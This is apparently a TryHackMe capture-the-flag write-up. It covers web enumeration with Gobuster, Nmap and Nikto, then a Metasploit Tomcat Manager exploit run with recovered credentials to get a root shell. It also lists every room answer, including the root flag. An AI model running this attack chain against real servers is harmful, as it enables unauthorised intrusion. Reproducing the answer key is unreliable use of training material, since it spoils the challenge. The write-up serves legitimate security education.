# TryHackMe — toolsRus Writeup

**Room:** toolsRus
**Category:** Web Enumeration / Exploitation
**Tools used:** Gobuster, Nmap, Nikto, Metasploit

---

## Overview

This room focuses on using common enumeration tools (Gobuster, Nmap, Nikto) to discover hidden directories, services, and credentials on a target web server, then using Metasploit to exploit a vulnerable Apache Tomcat instance and gain root access.

---

## 1. Directory Enumeration with Gobuster

**Question:** What directory can you find that begins with a "g"?

**Answer:** `guidelines`

**Command used:**
```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -t 20 -o out.txt
```

Running Gobuster against the target's web root with the `dirb common.txt` wordlist revealed several directories, including one named `guidelines`.

---

## 2. Finding a Name in the Discovered Directory

**Question:** Whose name can you find from this directory?

**Answer:** `bob`

After identifying the `/guidelines` directory from the Gobuster scan, I visited it directly in the browser and found a reference to the name **bob** on the page.

---

## 3. Directory with Basic Authentication

**Question:** What directory has basic authentication?

**Answer:** `protected`

The Gobuster results also returned a `/protected` directory. Visiting it in the browser triggered an HTTP Basic Authentication prompt.

---

## 4. Additional Open Web Service Port

**Question:** What other port that serves a web service is open on the machine?

**Answer:** `1234`

**Command used:**
```bash
nmap -A -sV -T4 -Pn <IP> -oN out.txt
```

A full Nmap scan with service/version detection revealed an additional open port, **1234**, which was also serving a web service.

---

## 5. Software Name and Version on Port 1234

**Question:** What is the name and version of the software running on the port from question 4?

**Answer:** `Apache Tomcat/7.0.88`

Visiting `http://<IP>:1234` in the browser displayed the software name and version directly in the page header/title, confirming it was running **Apache Tomcat 7.0.88**. This was also confirmed by the Nmap service detection output.

---

## 6. Nikto Scan with Discovered Credentials

**Question:** Use Nikto with the credentials you have found and scan the `/manager/html` directory on the port found above. How many "+" items (documented items) are reported?

**Answer:** `5`

**Command used:**
```bash
nikto -h http://<IP>:1234/manager/html -id bob:bubbles
```

Using the credentials recovered from the `/protected` basic-auth directory, Nikto was run against the Tomcat `/manager/html` path and returned 5 flagged items.

---

## 7. Web Server Version

**Question:** What is the server version?

**Answer:** `Apache/2.4.18`

This was identified from the earlier full Nmap scan output (`-A -sV` results), which included the server banner.

---

## 8. Apache-Coyote Version

**Question:** What version of Apache-Coyote is this service using?

**Answer:** `1.1`

This detail was also present in the same Nmap scan results, listed alongside the Tomcat service banner.

---

## 9. Gaining a Shell via Metasploit

**Question:** What user did you get a shell as?

**Answer:** `root`

**Steps taken:**

1. Launched Metasploit:
   ```bash
   msfconsole
   ```
2. Searched for a relevant exploit module:
   ```bash
   search tomcat
   ```
3. Selected the Tomcat Manager exploit from the results:
   ```bash
   use 18
   ```
4. Viewed the required options:
   ```bash
   show options
   ```
5. Configured the exploit with the credentials and target details found earlier:
   ```bash
   set HttpPassword bubbles
   set HttpUsername bob
   set RHOSTS <IP>
   set RPORT 1234
   ```
6. Verified the target was vulnerable:
   ```bash
   check
   ```
7. Ran the exploit:
   ```bash
   exploit
   ```
8. Dropped into a shell:
   ```bash
   shell
   ```
9. Confirmed the user context:
   ```bash
   getuid
   ```

This confirmed shell access was obtained as **root**, via an authenticated Tomcat Manager deployment of a malicious WAR payload.

---

## 10. Root Flag

**Question:** What flag is found in the root directory?

**Answer:** `ff1fc4a81affcc7688cf89ae7dc6e0e1`

From the obtained shell:
```bash
cd /root
ls
cat flag.txt
```

This returned the flag located in `/root/flag.txt`.

---

## Summary

| Step | Finding |
|------|---------|
| Hidden directory (starts with "g") | `guidelines` |
| Name found | `bob` |
| Auth-protected directory | `protected` |
| Additional web service port | `1234` |
| Software on port 1234 | Apache Tomcat 7.0.88 |
| Nikto manager scan findings | 5 items |
| Server version | Apache/2.4.18 |
| Apache-Coyote version | 1.1 |
| Shell access user | root |
| Root flag | `ff1fc4a81affcc7688cf89ae7dc6e0e1` |

**Key takeaway:** Weak/default credentials on an exposed Tomcat Manager interface, combined with directory enumeration leaking both usernames and a basic-auth protected path, allowed full chain-exploitation from reconnaissance to root-level remote code execution.
